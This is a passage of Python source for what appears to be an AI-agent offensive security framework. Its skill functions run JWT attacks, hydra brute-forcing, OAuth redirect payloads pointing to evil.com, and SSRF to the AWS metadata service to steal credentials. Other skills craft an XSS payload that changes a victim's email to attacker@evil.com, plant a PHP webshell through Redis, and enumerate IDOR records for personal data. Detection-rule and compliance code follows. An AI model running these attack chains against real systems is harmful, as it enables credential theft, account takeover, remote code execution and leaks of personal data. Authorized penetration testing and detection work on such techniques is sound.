                    if jwt_token:
                        break

    if not jwt_token:
        result.summary = "No JWT token found to test"
        result.status = SkillStatus.FAILED
        result.total_duration_s = time.monotonic() - t0
        return result

    # JWT attack modes
    attacks = [
        ("none_alg", {"token": jwt_token, "attack": "none_algorithm"}),
        ("key_confusion", {"token": jwt_token, "attack": "key_confusion"}),
        ("expired_token", {"token": jwt_token, "attack": "expired_check"}),
        ("jwk_injection", {"token": jwt_token, "attack": "jwk_inject"}),
        ("jku_ssrf", {"token": jwt_token, "attack": "jku_ssrf", "url": target}),
    ]

    for attack_name, attack_params in attacks:
        sr = await _run_tool(executor, "auth.jwt_tool", attack_params,
                             f"jwt_{attack_name}", tgraph, agent_id, timeout_s=60.0)
        result.merge_step(sr)
        if sr.success and any(s in sr.stdout.lower() for s in ["vulnerable", "success", "[+]", "bypass"]):
            result.findings.append({
                "type": f"jwt_{attack_name}",
                "severity": "critical" if attack_name in ("none_alg", "key_confusion") else "high",
                "target": target,
                "evidence": sr.stdout[:512],
            })

    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(attacks)} JWT attacks, found {len(result.findings)} issues"
    return _finalize_result(result)


@_registry.skill(
    name="brute_force_login",
    description="Brute force login with common credentials and leaked password lists",
    category="auth",
    required_tools=["auth.hydra"],
    estimated_duration_sec=300,
    tags=["auth", "brute_force", "credentials", "hydra"],
)
async def brute_force_login(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Brute force login endpoint with common credentials."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="brute_force_login", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    login_path = params.get("login_path", "/login")
    username_field = params.get("username_field", "username")
    password_field = params.get("password_field", "password")
    usernames = params.get("usernames", ["admin", "root", "test", "user", "guest", "administrator"])
    failure_string = params.get("failure_string", "Invalid")

    from urllib.parse import urlparse
    parsed = urlparse(target)
    host = parsed.hostname or target
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    scheme = parsed.scheme or "http"

    sr = await _run_tool(executor, "auth.hydra", {
        "target": host,
        "port": port,
        "service": "http-post-form" if scheme == "http" else "https-post-form",
        "login_path": login_path,
        "username_field": username_field,
        "password_field": password_field,
        "usernames": usernames,
        "failure_string": failure_string,
        "threads": 4,
        "timeout": 30,
    }, "hydra_brute", tgraph, agent_id, timeout_s=300.0)
    result.merge_step(sr)

    if sr.success:
        for line in sr.stdout.splitlines():
            if "login:" in line.lower() and "password:" in line.lower():
                result.findings.append({
                    "type": "weak_credentials",
                    "severity": "critical",
                    "target": target,
                    "evidence": line.strip()[:512],
                })

    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Brute force on {host}:{port}, found {len(result.findings)} valid credentials"
    return _finalize_result(result)


@_registry.skill(
    name="test_oauth_flows",
    description="Test OAuth redirect_uri manipulation, state bypass, and scope escalation",
    category="auth",
    required_tools=["enum.httpx"],
    estimated_duration_sec=120,
    tags=["auth", "oauth", "redirect_uri", "state_bypass"],
)
async def test_oauth_flows(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Test OAuth implementation for redirect_uri manipulation, state bypass, scope escalation."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_oauth_flows", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    oauth_endpoint = params.get("oauth_endpoint", f"{target}/oauth/authorize")
    client_id = params.get("client_id", "")
    redirect_uri = params.get("redirect_uri", target)

    # redirect_uri manipulation payloads
    redirect_payloads = [
        f"{redirect_uri}@evil.com",
        f"{redirect_uri}%40evil.com",
        f"{redirect_uri}/../evil.com",
        f"{redirect_uri}%252f%252fevil.com",
        "https://evil.com",
        f"{redirect_uri}#@evil.com",
        f"{redirect_uri}%23@evil.com",
        f"https://evil.com%23{redirect_uri}",
    ]

    for i, payload in enumerate(redirect_payloads):
        test_url = f"{oauth_endpoint}?response_type=code&client_id={client_id}&redirect_uri={payload}"
        sr = await _run_tool(executor, "enum.httpx", {
            "targets": [test_url], "follow_redirects": False,
            "status_code": True, "location": True,
        }, f"oauth_redirect_{i}", tgraph, agent_id, timeout_s=30.0)
        result.merge_step(sr)

        if sr.success:
            low = sr.stdout.lower()
            # Check if redirect to evil was accepted
            if "evil.com" in low and ("302" in sr.stdout or "301" in sr.stdout or "303" in sr.stdout):
                result.findings.append({
                    "type": "oauth_redirect_uri_bypass",
                    "severity": "critical",
                    "target": oauth_endpoint,
                    "payload": payload,
                    "evidence": sr.stdout[:512],
                })

    # State parameter bypass — omit state
    sr_state = await _run_tool(executor, "enum.httpx", {
        "targets": [f"{oauth_endpoint}?response_type=code&client_id={client_id}&redirect_uri={redirect_uri}"],
        "follow_redirects": False, "status_code": True,
    }, "oauth_no_state", tgraph, agent_id, timeout_s=30.0)
    result.merge_step(sr_state)
    if sr_state.success and "code=" in sr_state.stdout:
        result.findings.append({
            "type": "oauth_missing_state",
            "severity": "high",
            "target": oauth_endpoint,
            "evidence": "OAuth code returned without state parameter",
        })

    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(redirect_payloads)} redirect payloads, found {len(result.findings)} issues"
    return _finalize_result(result)


@_registry.skill(
    name="test_idor",
    description="Enumerate user IDs and compare responses between users for IDOR",
    category="auth",
    required_tools=["enum.httpx"],
    estimated_duration_sec=120,
    tags=["auth", "idor", "access_control", "bola"],
)
async def test_idor(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Enumerate user/object IDs and compare responses for unauthorized access (IDOR/BOLA)."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_idor", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Endpoints with ID params to test
    id_endpoints = params.get("endpoints", [
        f"{target}/api/users/{{id}}",
        f"{target}/api/accounts/{{id}}",
        f"{target}/api/orders/{{id}}",
        f"{target}/api/profile/{{id}}",
        f"{target}/users/{{id}}",
    ])

    auth_token = params.get("auth_token", "")
    own_id = params.get("own_id", "1")
    other_ids = params.get("other_ids", ["2", "3", "4", "5", "100", "999"])

    headers = {}
    if auth_token:
        headers["Authorization"] = f"Bearer {auth_token}"

    for endpoint_tpl in id_endpoints[:10]:
        # First, get own resource (baseline)
        own_url = endpoint_tpl.replace("{id}", own_id)
        sr_own = await _run_tool(executor, "enum.httpx", {
            "targets": [own_url], "body_preview": 200, "status_code": True,
            "headers": headers,
        }, f"idor_own_{own_id}", tgraph, agent_id, timeout_s=20.0)
        result.merge_step(sr_own)

        if not sr_own.success or "200" not in sr_own.stdout:
            continue  # Endpoint not accessible even for own user

        # Now try other IDs
        for other_id in other_ids:
            other_url = endpoint_tpl.replace("{id}", other_id)
            sr_other = await _run_tool(executor, "enum.httpx", {
                "targets": [other_url], "body_preview": 200, "status_code": True,
                "headers": headers,
            }, f"idor_{other_id}", tgraph, agent_id, timeout_s=20.0)
            result.merge_step(sr_other)

            if sr_other.success and "200" in sr_other.stdout:
                # Got 200 for another user's resource — potential IDOR
                result.findings.append({
                    "type": "idor",
                    "severity": "high",
                    "target": other_url,
                    "evidence": f"Accessed user {other_id} resource with user {own_id} token",
                    "endpoint_template": endpoint_tpl,
                })

    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(id_endpoints)} endpoints for IDOR, found {len(result.findings)} issues"
    return _finalize_result(result)


# =========================================================================
# CLOUD SKILLS
# =========================================================================

@_registry.skill(
    name="aws_ssrf_to_creds",
    description="Exploit SSRF to reach IMDS, extract AWS keys, enumerate IAM permissions",
    category="cloud",
    required_tools=["enum.httpx", "cloud.ec2_imds", "cloud.iam_audit"],
    estimated_duration_sec=180,
    tags=["cloud", "aws", "ssrf", "imds", "iam"],
)
async def aws_ssrf_to_creds(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Exploit SSRF to reach EC2 IMDS, extract AWS credentials, enumerate IAM permissions."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="aws_ssrf_to_creds", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    ssrf_param = params.get("param", "url")

    # IMDS endpoints to try (v1 and v2)
    imds_urls = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.169.254/latest/dynamic/instance-identity/document",
        "http://[fd00:ec2::254]/latest/meta-data/",  # IPv6
    ]

    # Step 1: Probe for SSRF via the vulnerable parameter
    creds_found = False
    iam_role = ""
    for imds_url in imds_urls:
        sep = "&" if "?" in target else "?"
        ssrf_url = f"{target}{sep}{ssrf_param}={imds_url}"
        sr = await _run_tool(executor, "enum.httpx", {
            "targets": [ssrf_url], "body_preview": 1000, "status_code": True,
        }, f"ssrf_imds_{len(result.steps)}", tgraph, agent_id, timeout_s=30.0)
        result.merge_step(sr)

        if sr.success and ("iam" in sr.stdout.lower() or "security-credentials" in sr.stdout.lower()):
            result.findings.append({
                "type": "ssrf_to_imds",
                "severity": "critical",
                "target": target,
                "param": ssrf_param,
                "imds_url": imds_url,
                "evidence": sr.stdout[:512],
            })
            # Extract IAM role name from response
            for line in sr.stdout.splitlines():
                stripped = line.strip()
                if stripped and not stripped.startswith("{") and not stripped.startswith("<"):
                    iam_role = stripped
                    break

    # Step 2: If we found a role, try to get credentials
    if iam_role:
        creds_url = f"http://169.254.169.254/latest/meta-data/iam/security-credentials/{iam_role}"
        sep = "&" if "?" in target else "?"
        ssrf_url = f"{target}{sep}{ssrf_param}={creds_url}"
        sr_creds = await _run_tool(executor, "enum.httpx", {
            "targets": [ssrf_url], "body_preview": 2000, "status_code": True,
        }, "ssrf_get_creds", tgraph, agent_id, timeout_s=30.0)
        result.merge_step(sr_creds)

        if sr_creds.success and "AccessKeyId" in sr_creds.stdout:
            creds_found = True
            result.findings.append({
                "type": "aws_credential_theft",
                "severity": "critical",
                "target": target,
                "iam_role": iam_role,
                "evidence": "AWS credentials extracted via SSRF -> IMDS",
            })

    # Step 3: IAM enumeration if creds were found
    if creds_found:
        sr_iam = await _run_tool(executor, "cloud.iam_audit", {
            "target": target, "check_privesc": True,
        }, "iam_enum", tgraph, agent_id, timeout_s=60.0)
        result.merge_step(sr_iam)

    result.context = {"iam_role": iam_role, "creds_found": creds_found}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"SSRF-to-IMDS: role={iam_role or 'none'}, creds={'extracted' if creds_found else 'not found'}"
    result.suggested_skills = ["s3_bucket_audit"] if creds_found else []
    return _finalize_result(result)


@_registry.skill(
    name="s3_bucket_audit",
    description="Enumerate S3 buckets, check ACLs, test read/write access",
    category="cloud",
    required_tools=["cloud.s3_enum"],
    estimated_duration_sec=120,
    tags=["cloud", "aws", "s3", "bucket", "acl"],
)
async def s3_bucket_audit(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Enumerate S3 buckets for the target, check ACLs, test read/write access."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="s3_bucket_audit", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Generate bucket name candidates from target domain
    from urllib.parse import urlparse
    parsed = urlparse(target)
    domain = parsed.hostname or target
    domain_parts = domain.replace(".", "-").split("-")
    base_name = domain.replace(".", "-")

    bucket_candidates = [
        base_name, f"{base_name}-assets", f"{base_name}-backup",
        f"{base_name}-dev", f"{base_name}-staging", f"{base_name}-prod",
        f"{base_name}-uploads", f"{base_name}-media", f"{base_name}-static",
        f"{base_name}-logs", f"{base_name}-data",
    ]
    bucket_candidates.extend(params.get("extra_buckets", []))

    # Step 1: Check each bucket
    for bucket in bucket_candidates[:20]:
        sr = await _run_tool(executor, "cloud.s3_enum", {
            "bucket": bucket,
            "check_acl": True,
            "check_policy": True,
            "try_list": True,
            "try_write": True,
        }, f"s3_{bucket}", tgraph, agent_id, timeout_s=30.0)
        result.merge_step(sr)

        if sr.success:
            low = sr.stdout.lower()
            if "public" in low or "listable" in low or "writable" in low:
                severity = "critical" if "writable" in low else "high"
                result.findings.append({
                    "type": "s3_misconfiguration",
                    "severity": severity,
                    "target": f"s3://{bucket}",
                    "evidence": sr.stdout[:512],
                })

    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Audited {len(bucket_candidates)} buckets, found {len(result.findings)} misconfigured"
    return _finalize_result(result)


@_registry.skill(
    name="k8s_escape_check",
    description="Detect container environment, check capabilities, attempt container escape",
    category="cloud",
    required_tools=["container.escape_check", "container.sock_abuse", "k8s.rbac_enum"],
    estimated_duration_sec=120,
    tags=["cloud", "kubernetes", "container", "escape", "rbac"],
)
async def k8s_escape_check(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Detect if target is containerized, check capabilities, attempt escape to host."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="k8s_escape_check", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Container detection and capability check
    sr1 = await _run_tool(executor, "container.escape_check", {
        "target": target, "check_capabilities": True,
        "check_mounts": True, "check_service_account": True,
    }, "container_detect", tgraph, agent_id, timeout_s=60.0)
    result.merge_step(sr1)

    # Step 2: Docker socket abuse check
    sr2 = await _run_tool(executor, "container.sock_abuse", {
        "target": target, "check_docker_sock": True,
        "check_containerd_sock": True,
    }, "sock_check", tgraph, agent_id, timeout_s=60.0)
    result.merge_step(sr2)
    if sr2.success and ("docker.sock" in sr2.stdout.lower() or "escape" in sr2.stdout.lower()):
        result.findings.append({
            "type": "container_escape",
            "severity": "critical",
            "target": target,
            "evidence": sr2.stdout[:512],
        })

    # Step 3: K8s RBAC enumeration
    sr3 = await _run_tool(executor, "k8s.rbac_enum", {
        "target": target, "check_secrets": True,
        "check_pods": True, "check_nodes": True,
    }, "rbac_enum", tgraph, agent_id, timeout_s=60.0)
    result.merge_step(sr3)
    if sr3.success and any(
        s in sr3.stdout.lower()
        for s in ["cluster-admin", "create pods", "get secrets", "privileged"]
    ):
        result.findings.append({
            "type": "k8s_rbac_escalation",
            "severity": "critical",
            "target": target,
            "evidence": sr3.stdout[:512],
        })

    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Container escape check: {len(result.findings)} issues found"
    return _finalize_result(result)


# =========================================================================
# CHAIN SKILLS (multi-vulnerability chaining)
# =========================================================================

@_registry.skill(
    name="chain_xss_to_ato",
    description="Find XSS -> find CSRF -> chain into account takeover",
    category="chain",
    required_tools=["xss.dalfox", "recon.katana", "enum.httpx"],
    estimated_duration_sec=360,
    tags=["chain", "xss", "csrf", "account_takeover"],
)
async def chain_xss_to_ato(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Chain XSS + CSRF into account takeover: find XSS, find state-changing endpoints, craft ATO payload."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    registry = get_registry()
    result = SkillResult(skill_name="chain_xss_to_ato", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Phase 1: Find XSS (compose with test_xss_reflected skill)
    xss_skill = registry.get("test_xss_reflected")
    xss_result = None
    if xss_skill:
        xss_result = await xss_skill.execute(target, params, context)
        result.steps.extend(xss_result.steps)

    xss_endpoints = []
    if xss_result and xss_result.findings:
        xss_endpoints = [f["target"] for f in xss_result.findings]
    elif params.get("xss_url"):
        xss_endpoints = [params["xss_url"]]

    if not xss_endpoints:
        result.summary = "No XSS found — cannot chain to ATO"
        result.total_duration_s = time.monotonic() - t0
        result.status = SkillStatus.FAILED
        return result

    # Phase 2: Find CSRF-vulnerable state-changing endpoints
    csrf_targets = [
        f"{target}/api/account/email",
        f"{target}/api/account/password",
        f"{target}/api/profile/update",
        f"{target}/settings/change-password",
        f"{target}/account/update",
    ]
    csrf_targets.extend(params.get("csrf_endpoints", []))

    csrf_vulnerable = []
    for csrf_url in csrf_targets[:8]:
        sr = await _run_tool(executor, "enum.httpx", {
            "targets": [csrf_url], "method": "POST",
            "include_response_header": True, "status_code": True,
        }, f"csrf_check_{len(result.steps)}", tgraph, agent_id, timeout_s=20.0)
        result.merge_step(sr)

        if sr.success:
            headers_low = sr.stdout.lower()
            # No CSRF token or SameSite=None indicates CSRF vulnerability
            if "200" in sr.stdout or "302" in sr.stdout:
                if "csrf" not in headers_low and "samesite=strict" not in headers_low:
                    csrf_vulnerable.append(csrf_url)

    # Phase 3: Generate ATO chain payload
    if xss_endpoints and csrf_vulnerable:
        chain_target = csrf_vulnerable[0]
        ato_payload = (
            f"<script>"
            f"fetch('{chain_target}', {{"
            f"method: 'POST', credentials: 'include', "
            f"headers: {{'Content-Type': 'application/json'}}, "
            f"body: JSON.stringify({{email: 'attacker@evil.com'}})"
            f"}})"
            f"</script>"
        )
        result.findings.append({
            "type": "xss_to_account_takeover",
            "severity": "critical",
            "target": target,
            "xss_url": xss_endpoints[0],
            "csrf_url": chain_target,
            "chain_description": "XSS -> CSRF -> Account Takeover",
            "poc_payload": ato_payload[:1024],
        })

    result.context = {"xss_endpoints": xss_endpoints, "csrf_vulnerable": csrf_vulnerable}
    result.total_duration_s = time.monotonic() - t0
    result.summary = (
        f"XSS: {len(xss_endpoints)} found, CSRF: {len(csrf_vulnerable)} vulnerable, "
        f"ATO chain: {'SUCCESS' if result.findings else 'no chain possible'}"
    )
    return _finalize_result(result)


@_registry.skill(
    name="chain_ssrf_to_rce",
    description="Find SSRF -> reach internal service -> exploit for RCE",
    category="chain",
    required_tools=["enum.httpx", "enum.arjun"],
    estimated_duration_sec=300,
    tags=["chain", "ssrf", "rce", "internal_service"],
)
async def chain_ssrf_to_rce(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Chain SSRF to RCE: find SSRF, probe internal services, exploit for code execution."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="chain_ssrf_to_rce", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    ssrf_param = params.get("param", "")

    # Phase 1: Discover SSRF-capable parameters
    if not ssrf_param:
        sr1 = await _run_tool(executor, "enum.arjun", {
            "url": target, "method": "GET,POST", "stable": True,
        }, "arjun_ssrf", tgraph, agent_id)
        result.merge_step(sr1)

        ssrf_candidates = ["url", "uri", "path", "redirect", "next", "link", "src",
                           "href", "callback", "webhook", "proxy", "fetch"]
        if sr1.success:
            for line in sr1.stdout.splitlines():
                stripped = line.strip()
                if stripped and not stripped.startswith("["):
                    ssrf_candidates.append(stripped)

        # Test each param for SSRF
        for p in ssrf_candidates[:15]:
            # Use a unique canary to detect blind SSRF
            canary_url = "http://169.254.169.254/latest/meta-data/"
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}{p}={canary_url}"
            sr = await _run_tool(executor, "enum.httpx", {
                "targets": [test_url], "body_preview": 500, "status_code": True,
            }, f"ssrf_test_{p}", tgraph, agent_id, timeout_s=20.0)
            result.merge_step(sr)

            if sr.success and any(
                indicator in sr.stdout.lower()
                for indicator in ["ami-", "instance-id", "iam", "meta-data", "security-credentials"]
            ):
                ssrf_param = p
                result.findings.append({
                    "type": "ssrf",
                    "severity": "high",
                    "target": target,
                    "param": p,
                })
                break

    if not ssrf_param:
        result.summary = "No SSRF parameter found — cannot chain to RCE"
        result.total_duration_s = time.monotonic() - t0
        result.status = SkillStatus.FAILED
        return result

    # Phase 2: Probe internal services via SSRF
    internal_targets = [
        "http://127.0.0.1:6379/info",           # Redis
        "http://127.0.0.1:9200/_cluster/health", # Elasticsearch
        "http://127.0.0.1:11211/stats",          # Memcached
        "http://127.0.0.1:8500/v1/agent/self",   # Consul
        "http://127.0.0.1:2375/version",         # Docker API
        "http://127.0.0.1:8080/",                # Internal web service
        "http://127.0.0.1:3000/",                # Internal app
    ]

    reachable_services = []
    for internal_url in internal_targets:
        sep = "&" if "?" in target else "?"
        ssrf_url = f"{target}{sep}{ssrf_param}={internal_url}"
        sr = await _run_tool(executor, "enum.httpx", {
            "targets": [ssrf_url], "body_preview": 500, "status_code": True,
        }, f"ssrf_internal_{len(result.steps)}", tgraph, agent_id, timeout_s=20.0)
        result.merge_step(sr)

        if sr.success and "200" in sr.stdout and len(sr.stdout) > 50:
            reachable_services.append({"url": internal_url, "response_preview": sr.stdout[:256]})

    # Phase 3: Exploit reachable services for RCE
    for svc in reachable_services:
        svc_url = svc["url"]
        if "6379" in svc_url:  # Redis — try command exec
            rce_payload = "http://127.0.0.1:6379/\r\nSET shell '<?php system($_GET[\"cmd\"]); ?>'\r\n"
            sep = "&" if "?" in target else "?"
            sr = await _run_tool(executor, "enum.httpx", {
                "targets": [f"{target}{sep}{ssrf_param}={rce_payload}"],
                "body_preview": 500,
            }, "redis_rce", tgraph, agent_id, timeout_s=30.0)
            result.merge_step(sr)
            if sr.success:
                result.findings.append({
                    "type": "ssrf_to_rce_via_redis",
                    "severity": "critical",
                    "target": target,
                    "chain": "SSRF -> Redis -> Webshell",
                })
        elif "2375" in svc_url:  # Docker API — container create
            result.findings.append({
                "type": "ssrf_to_docker_api",
                "severity": "critical",
                "target": target,
                "chain": "SSRF -> Docker API -> Container Escape",
                "evidence": svc["response_preview"],
            })

    result.context = {"ssrf_param": ssrf_param, "reachable_services": reachable_services}
    result.total_duration_s = time.monotonic() - t0
    result.summary = (
        f"SSRF via '{ssrf_param}', {len(reachable_services)} internal services reachable, "
        f"{len(result.findings)} exploitation paths"
    )
    return _finalize_result(result)


@_registry.skill(
    name="chain_idor_to_data_exfil",
    description="Find IDOR -> enumerate all records -> extract PII",
    category="chain",
    required_tools=["enum.httpx"],
    estimated_duration_sec=240,
    tags=["chain", "idor", "data_exfiltration", "pii"],
)
async def chain_idor_to_data_exfil(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Chain IDOR to data exfiltration: find IDOR, enumerate records, quantify data exposure."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    registry = get_registry()
    result = SkillResult(skill_name="chain_idor_to_data_exfil", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Phase 1: Find IDOR (compose with test_idor skill)
    idor_skill = registry.get("test_idor")
    idor_result = None
    if idor_skill:
        idor_result = await idor_skill.execute(target, params, context)
        result.steps.extend(idor_result.steps)

    idor_endpoints = []
    if idor_result and idor_result.findings:
        idor_endpoints = [
            f["endpoint_template"]
            for f in idor_result.findings
            if "endpoint_template" in f
        ]
    elif params.get("idor_endpoint"):
        idor_endpoints = [params["idor_endpoint"]]

    if not idor_endpoints:
        result.summary = "No IDOR found — cannot chain to data exfiltration"
        result.total_duration_s = time.monotonic() - t0
        result.status = SkillStatus.FAILED
        return result

    # Phase 2: Enumerate records to quantify exposure
    auth_token = params.get("auth_token", "")
    headers = {}
    if auth_token:
        headers["Authorization"] = f"Bearer {auth_token}"

    total_accessible = 0
    pii_fields_found = set()
    pii_indicators = ["email", "phone", "ssn", "address", "dob", "credit_card",
                      "password", "secret", "token", "name", "birth"]

    for endpoint_tpl in idor_endpoints[:3]:
        # Enumerate a sample range (1-100)
        accessible_count = 0
        for test_id in range(1, 101):
            test_url = endpoint_tpl.replace("{id}", str(test_id))
            sr = await _run_tool(executor, "enum.httpx", {
                "targets": [test_url], "body_preview": 500,
                "status_code": True, "headers": headers,
            }, f"enum_{test_id}", tgraph, agent_id, timeout_s=10.0)
            result.merge_step(sr)

            if sr.success and "200" in sr.stdout:
                accessible_count += 1
                # Check for PII in response
                low = sr.stdout.lower()
                for pii in pii_indicators:
                    if pii in low:
                        pii_fields_found.add(pii)

            # Early termination — if first 5 all fail, skip this endpoint
            if test_id == 5 and accessible_count == 0:
                break

        total_accessible += accessible_count

    if total_accessible > 0:
        result.findings.append({
            "type": "idor_data_exfiltration",
            "severity": "critical",
            "target": target,
            "accessible_records": total_accessible,
            "pii_fields": list(pii_fields_found),
            "chain_description": f"IDOR -> {total_accessible} records accessible, PII: {', '.join(pii_fields_found)}",
        })

    result.context = {"total_accessible": total_accessible, "pii_fields": list(pii_fields_found)}
    result.total_duration_s = time.monotonic() - t0
    result.summary = (
        f"IDOR enumeration: {total_accessible} records accessible, "
        f"PII fields: {', '.join(pii_fields_found) or 'none detected'}"
    )
    return _finalize_result(result)


# =========================================================================
# DEFENSIVE SKILLS
# =========================================================================

@_registry.skill(
    name="generate_detection_rules",
    description="Given findings, generate Sigma/YARA/Snort detection rules",
    category="defensive",
    required_tools=[],
    estimated_duration_sec=30,
    tags=["defensive", "sigma", "yara", "snort", "detection"],
)
async def generate_detection_rules(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Generate detection rules (Sigma, YARA, Snort) for discovered findings."""
    result = SkillResult(skill_name="generate_detection_rules", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    findings = params.get("findings", context.get("findings", []))
    if not findings:
        result.summary = "No findings provided — cannot generate rules"
        result.status = SkillStatus.FAILED
        result.total_duration_s = time.monotonic() - t0
        return result

    rules: List[Dict[str, Any]] = []

    for finding in findings[:20]:
        finding_type = finding.get("type", "unknown")
        finding_target = finding.get("target", target)

        # Sigma rule
        sigma_rule = {
            "title": f"VEXT Detection: {finding_type} on {finding_target}",
            "status": "experimental",
            "logsource": {"category": "webserver", "product": "any"},
            "detection": {"selection": {}, "condition": "selection"},
            "level": "high",
            "format": "sigma",
        }

        if "sqli" in finding_type:
            sigma_rule["detection"]["selection"] = {
                "cs-uri-query|contains": ["' OR ", "UNION SELECT", "1=1", "' AND '"],
            }
        elif "xss" in finding_type:
            sigma_rule["detection"]["selection"] = {
                "cs-uri-query|contains": ["<script>", "javascript:", "onerror=", "onload="],
            }
        elif "ssrf" in finding_type:
            sigma_rule["detection"]["selection"] = {
                "cs-uri-query|contains": ["169.254.169.254", "127.0.0.1", "localhost"],
            }
        elif "command_injection" in finding_type or "cmdi" in finding_type:
            sigma_rule["detection"]["selection"] = {
                "cs-uri-query|contains": ["; id", "| cat", "$(whoami)", "`id`"],
            }
        elif "idor" in finding_type:
            sigma_rule["detection"]["selection"] = {
                "cs-uri|re": r"/api/(users|accounts|orders)/\d+",
            }
            sigma_rule["detection"]["condition"] = "selection | count() by cs-ip > 50"
        else:
            sigma_rule["detection"]["selection"] = {
                "cs-uri-query|contains": [finding_target],
            }

        rules.append(sigma_rule)

        # Snort rule for network-level detection
        snort_rule = {
            "format": "snort",
            "type": finding_type,
            "rule": (
                f'alert tcp any any -> any 80 '
                f'(msg:"VEXT {finding_type} attempt"; '
                f'content:"{finding_target}"; sid:1000{len(rules)}; rev:1;)'
            ),
        }
        rules.append(snort_rule)

    result.context = {"detection_rules": rules}
    result.discoveries = [{"type": "detection_rules", "count": len(rules), "rules": rules}]
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Generated {len(rules)} detection rules for {len(findings)} findings"
    result.status = SkillStatus.COMPLETED
    return result


@_registry.skill(
    name="compliance_gap_analysis",
    description="Map findings to PCI-DSS/SOC2/HIPAA requirements, identify compliance gaps",
    category="defensive",
    required_tools=[],
    estimated_duration_sec=15,
    tags=["defensive", "compliance", "pci", "soc2", "hipaa"],
)
async def compliance_gap_analysis(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Map findings to compliance frameworks (PCI-DSS, SOC2, HIPAA) and identify gaps."""
    result = SkillResult(skill_name="compliance_gap_analysis", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    findings = params.get("findings", context.get("findings", []))

    # Mapping of vulnerability types to compliance requirements
    compliance_map: Dict[str, Dict[str, List[str]]] = {
        "sqli": {
            "PCI-DSS": ["6.5.1 - Injection flaws", "6.6 - Web application firewall"],
            "SOC2": ["CC6.1 - Logical access security"],
            "HIPAA": ["164.312(a)(1) - Access control"],
        },
        "xss": {
            "PCI-DSS": ["6.5.7 - Cross-site scripting"],
            "SOC2": ["CC6.1 - Logical access security"],
            "HIPAA": ["164.312(e)(1) - Transmission security"],
        },
        "weak_credentials": {
            "PCI-DSS": ["8.2 - Authentication management", "8.5 - Shared authentication"],
            "SOC2": ["CC6.1 - Logical access security", "CC6.2 - User authentication"],
            "HIPAA": ["164.312(d) - Person authentication"],
        },
        "idor": {
            "PCI-DSS": ["7.1 - Access control", "7.2 - Access control systems"],
            "SOC2": ["CC6.3 - Role-based access"],
            "HIPAA": ["164.312(a)(1) - Access control"],
        },
        "ssrf": {
            "PCI-DSS": ["6.5.1 - Injection flaws", "1.3 - Network segmentation"],
            "SOC2": ["CC6.6 - System boundaries"],
            "HIPAA": ["164.312(e)(1) - Transmission security"],
        },
        "hardcoded_secret": {
            "PCI-DSS": ["3.4 - Render PAN unreadable", "6.5.3 - Insecure cryptographic storage"],
            "SOC2": ["CC6.7 - Data classification"],
            "HIPAA": ["164.312(a)(2)(iv) - Encryption"],
        },
        "subdomain_takeover": {
            "PCI-DSS": ["2.1 - Default configurations"],
            "SOC2": ["CC6.6 - System boundaries"],
            "HIPAA": [],
        },
        "container_escape": {
            "PCI-DSS": ["2.2 - System hardening", "6.5.1 - Injection flaws"],
            "SOC2": ["CC6.6 - System boundaries", "CC7.1 - System monitoring"],
            "HIPAA": ["164.312(a)(1) - Access control"],
        },
    }

    gaps: List[Dict[str, Any]] = []
    frameworks_impacted: Dict[str, set] = {"PCI-DSS": set(), "SOC2": set(), "HIPAA": set()}

    for finding in findings:
        ftype = finding.get("type", "unknown")
        # Normalize type for lookup
        for key in compliance_map:
            if key in ftype.lower():
